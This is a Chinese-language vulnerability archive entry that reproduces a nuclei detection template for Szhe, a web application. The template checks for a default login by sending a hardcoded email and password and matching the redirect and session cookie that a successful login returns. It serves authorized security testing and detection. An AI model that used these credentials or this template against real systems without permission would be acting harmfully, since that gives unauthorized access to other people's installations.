---
title: 'szhe-default-login: Szhe Default Login'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Szhe
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/szhe/szhe-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Q4DWsZ2LYzTXq8rA-NV3VWB1s2RXbTYdR0klol7HamLJSeps8gAn4H3YVQdtIQ7pveEPFMFj
references:
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/runZeroInc/nuclei-templates
---

# szhe-default-login: Szhe Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q4DWsZ2LYzTXq8rA-NV3VWB1s2RXbTYdR0klol7HamLJSeps8gAn4H3YVQdtIQ7pveEPFMFj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Szhe
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Szhe default login information was discovered.

## PoC

```yaml
id: szhe-default-login

info:
  name: Szhe Default Login
  author: pikpikcu
  severity: medium
  description: Szhe default login information was discovered.
  reference:
    - https://github.com/Cl0udG0d/SZhe_Scan
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: szhe,default-login,vuln

http:
  - raw:
      - |
        POST /login/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        email={{username}}&password={{password}}&remeber=true

    payloads:
      username:
        - springbird@qq.com
      password:
        - springbird
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'You should be redirected automatically to target URL: <a href="/">/</a>'

      - type: word
        words:
          - 'Set-Cookie: session'
        part: header

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100f66e2dc802a0cb92e2c21af9c1ec8db1a12d5535d6227c43a1b7c299eee9f7cd022100f8a905a6a877ae20ec094f00eda445fee155bfbda952335239dcc1a3f83b6065:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_szhe-default-login-szhe-default-login.yaml`](../../pocs/2025/2025_szhe-default-login-szhe-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/szhe/szhe-default-login.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/runZeroInc/nuclei-templates
